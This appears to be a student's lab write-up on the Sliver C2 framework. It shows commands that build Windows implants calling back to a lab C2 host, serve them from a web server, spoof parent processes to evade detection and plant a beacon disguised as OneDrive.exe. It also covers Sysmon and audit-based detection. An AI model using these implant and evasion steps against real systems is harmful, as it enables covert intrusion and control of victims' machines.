## Working with Sliver
## Starting Sliver
* Install Sliver with `sudo apt install sliver` on your Kali box
* Start Sliver with `sliver-server` 
### Deliverable 1.1
* The protocol being used is GRPC and the port it is running on is 31337
* gRPC is a modern open source high performance Remote Procedure Call (RPC) framework that can run in any environment. It can efficiently connect services in and across data centers with pluggable support for load balancing, tracing, health checking and authentication. It is also applicable in last mile of distributed computing to connect devices, mobile applications and browsers to backend services.
  * Source: https://grpc.io/
* ![{8F339BF3-7797-40F2-8800-93D36B4D81C0}](https://github.com/user-attachments/assets/e0e879c6-ed29-411a-b8cb-7e7aa8acb49b)
## New Client
```
new-operator -n erik -l 192.168.56.50
```
## Creating and Using Implants
```
profiles new --mtls 192.168.56.50 --format exe --os windows --arch amd64 windows-session
```
* Breakdown of the options:
  * new: to tell Sliver we want to create a new profile
  * mtls: the type of communication channel to be used
  * format: the type of implant
  * os: the targeted operating system
  * arch: the architecture used by our targeted system
  * windows-session: the name of our new profile (it could be anything of your choice)
```
profiles new beacon --mtls 192.168.56.50 --format exe --seconds 5 --jitter 3 --os windows --arch amd64 windows-beacon
```
* Breakdown of the new options:
  * seconds: duration to connect back to the C2
  * jitter: randomize the call back to home
  * windows-beacon: the name used for this profile (it could be anything of your choice)
### Deliverable 2.1
* ![{605F3FA5-F917-456D-A452-AC8B1B00EED1}](https://github.com/user-attachments/assets/2fc4abc0-6f7f-46ec-9ea6-9427b41f3af0)
## Generating Implants & Starting a Web Server
```
profiles generate --save ~/Public/imp1.exe windows-session
```
* ![{CD4E6657-0EFA-43E6-B071-8E27630FF4DB}](https://github.com/user-attachments/assets/a952da7b-0f40-4f16-9ce9-db8a15b0d8cb)
```
profiles generate --save ~/Public/beacon1.exe windows-beacon
```
* ![{D65C92ED-9B1B-467E-95B8-7F57902B3396}](https://github.com/user-attachments/assets/e1bbed77-167d-43f4-8140-10c740c1cc92)
### Deliverable 2.2
* ![{38D0AF31-7740-4C25-8143-0600289E1D72}](https://github.com/user-attachments/assets/a1d2f6f9-73d5-4620-84b3-bbbf81c5d62d)
```
sudo python3 -m http.server 80
sudo mkdir /var/www/html/files
sudo cp ~/Public/*.exe /var/www/html/files
sudo chmod -R 755 /var/www/html/files/
ls -lha /var/www/html/files/
```
## Playing the Victim
* Turn off Windows Security on the GOAD-DC01 VM and download and run the implant from the web server hosted on the Kali box. This will create a session with the Sliver Server.
* ![{D93EDAE0-7C8C-4BBB-A101-A17530FBE9A6}](https://github.com/user-attachments/assets/db95fa57-ec8e-4331-9b8a-4203e024ed3c)
* ![{B18A71FB-D637-4CC8-8E93-AC5BC0EE9D5E}](https://github.com/user-attachments/assets/f3a58d98-706b-4334-9288-038f1d08f32c)
## Interacting with Our Sessions
* Activate the MTLS Listener with the Sliver command `mtls`
* Use the `sessions` command to list the sessions available and use `use <session-id>` to start a shell using that session
### Deliverable 3.1
* ![{3C823312-657F-4679-B95E-1700C9F165FC}](https://github.com/user-attachments/assets/1590b47b-4694-4bc3-be0d-e84bb1cb9756)
## PPID Spoofing
* On Sliver, use the `ps` command to locate `explorer.exe`. We are going to find its PID and spoof it so that the process we execute appears to have explorer.exe as its Parent Process, rather than our implant. We want our implant to go unnoticed, and if our implant starts running different applications, that will raise suspicion. 
  * ![{1702ED49-E5A3-4CAD-8DAA-36C5D0FCDC14}](https://github.com/user-attachments/assets/4d7d1ca9-59ec-4995-9b96-505f0a0516ab)
  * ![{F30E437E-0647-4564-9C09-3E10082AA695}](https://github.com/user-attachments/assets/e167a5f8-cef5-420c-834e-3cc8747f7b75)
* Also we have to edit our Sysmon configuration to ignore ProcessExplorer. This will prevent a flood of Sysmon events related to ProcessExplorer.
  * ![{467938E4-7FFC-4827-8F46-CD8DF8F6FA33}](https://github.com/user-attachments/assets/3e607fc7-5c18-449a-895e-ebfc5c82b75f)
  * ![{3A9F551F-77DD-401C-A8E1-154C9CA24249}](https://github.com/user-attachments/assets/30035202-0946-489b-8273-fa11461ed0f3)
### Deliverable 4.1
* ![{1350D7EB-4516-4390-8E75-D3CA5B796384}](https://github.com/user-attachments/assets/afd73a57-a834-447a-b36c-cc004a3267c6)
* **Note:** The CurrentDirectory field is not normal. If the process was not suspicious, the directory would be `C:\Windows\System32`. Currently `mspaint.exe` is running from the same location that our implant 
  * ![{F9B5B7DB-4345-41F6-8087-4A5D1556B42F}](https://github.com/user-attachments/assets/9840a777-a2f0-451d-beba-e25207a9ae1e)

* Update the `sysmonconfig.xml` to include Process Creation events coming from `svchost.exe`
  * ![{0CFBED04-0B6C-4F9A-9CDB-BEC6EED3ACE7}](https://github.com/user-attachments/assets/9a75d6e6-1a69-436b-b9fb-1b7022b48f86)

* Spoof the PID of an `svchost.exe` process that is running from the SAME session as the current user. In this situation we are in Session 1, so the available PIDs to use are 1616 and 3752.
  * ![{56EE4A24-6693-4B99-9549-994CD73332E1}](https://github.com/user-attachments/assets/bce9caaa-96c9-4935-89dd-98c029a8844b)
### Deliverable 4.2
  * ![{4315D24B-52D6-453B-9F6F-55AFE902C612}](https://github.com/user-attachments/assets/e9a9a6e1-606f-4321-9912-054cd3d6cadf)
* Use Sliver to spoof a PPID and run cmd.exe:
  * ![{DCAA71EB-E54A-4FD8-8B6E-6C359BD7D25D}](https://github.com/user-attachments/assets/6d324028-9d2b-40eb-ae94-8a9397596ce0)
  * ![{488F4712-AD37-4BB9-B486-F62E651C20FD}](https://github.com/user-attachments/assets/12eea794-ab9d-4140-8960-738c69ec444a)
## Enable Command Line Auditing
* Run `cmd.exe` as Administrator and follow the steps in the picture to enable auditing of Process Creation
  * ![{0E43E27A-0DBB-46FE-9D35-773DA946988E}](https://github.com/user-attachments/assets/c6d4b532-c78f-4f6a-8602-779df8e4ca13)
* ![{43C8B6A7-9257-40FA-B044-521A98ACED4E}](https://github.com/user-attachments/assets/ef824951-f382-4688-a4a1-388092a3e5dc)
### Deliverable 5.1
* ![{D345929C-BAB3-4C8B-8D7C-CE80E15E1A9A}](https://github.com/user-attachments/assets/0aff793f-c89d-48a3-937a-91889c50f2b3)
### Deliverable 5.2
* Edit the Sysmon config to exclude Process Access events from `procexp64.exe`
  * ![{0450D381-4463-4EC7-9234-0DDFF7115264}](https://github.com/user-attachments/assets/1437ee63-cc49-469f-acde-ba81a9d1af00)
  * ![{143C233B-FF17-4259-8A3B-7B1B9752C7C2}](https://github.com/user-attachments/assets/ce6278b1-fb5d-4a0a-bf24-ff787a2f0931)

## Process Injection
* Upload the beacon
  * ![{F4E41FFA-5319-4F92-8911-DC807F47CA04}](https://github.com/user-attachments/assets/ab9a1503-c0f9-4d1d-b873-b840587c0e29)
### Q&A: Why did we upload the beacon.exe to the C:\Users\Public directory?
* The Public folder is a folder that is accessible by anyone that uses that physical machine. Since we uploaded the beacon with the name OneDrive.exe, it is more likely that someone will click on it. We are not targeting one individual. We are essentially sending out bait and hoping an unsuspecting user bites. 
### Deliverable 6.1
* ![{FC518020-CE49-4E83-8C46-87EFED0EE2BE}](https://github.com/user-attachments/assets/2547b422-a74f-43dd-b227-4d056ca8d27a)
* ![{4D7A099D-10AB-4F40-8B73-367AEB630F45}](https://github.com/user-attachments/assets/b2fb6e74-4ae3-4691-be59-c92f4799cf62)
### Deliverable 6.2
* ![{CCF666A3-B90F-48A9-9A18-6D32FCD8F586}](https://github.com/user-attachments/assets/0e9a202e-95fb-4ac8-9aea-746ebf4557dc)
* ![{95B0B241-484E-4DF1-980F-60AB52D610D6}](https://github.com/user-attachments/assets/24ddce41-6b4c-43e6-9f26-9427dc7eb9f9)
* ![{FA4F9B84-1B1F-44BC-8724-312E20A72C59}](https://github.com/user-attachments/assets/b76fdc01-dbe1-40b4-bf34-db15f8cb3d47)
### Deliverable 6.3
* We cannot migrate to a PID in a different session because the user we are acting as does not have permission to access any sessions other than Session 1 at the moment. Sessions are a security boundary to prevent users from being able to manipulate system critical services and processes. Session 0 is the session that is dedicated to Windows Processes and Services. A negative session ID acts as a placeholder identifier that indicates a session that doesn't actually exist. It is basically representing a workload or activity that isn't tied to a specific user session. It is often used to identify background processes or system-level operations that might be blocking other sessions.
* ![{2D845E4B-9210-495E-9A9B-BE501B93E931}](https://github.com/user-attachments/assets/f1d13464-69a8-46f3-b886-2806f13f711b)


## Reflection
* This lab was very fun. Sliver C2 was my favorite lab in SEC-440 and this lab is certainly my favorite in this class so far. I enjoyed that the lab was very easy to follow, but if you took just a few extra moments to realize what is happening, you see some very cool things that aren't listed in the lab. For example, Sam and I recognized that the CurrentDirectory field in Event Viewer will show the directory where the implant is stored regardless of if you spoof your PID or not. Another cool thing that was not mentioned in the lab, but I had fun exploring was the difference between the beacon session and the implant session. The implant session will have a permanent and consistent network connection to the target. This can raise some suspicion. The beacon session, on the other hand, will communicate in intervals so that it looks less suspicious. The downside to that is that beacons will not run your commands immediately if there is no active network session. The commands will wait in a queue until the next time the beacon checks in.  








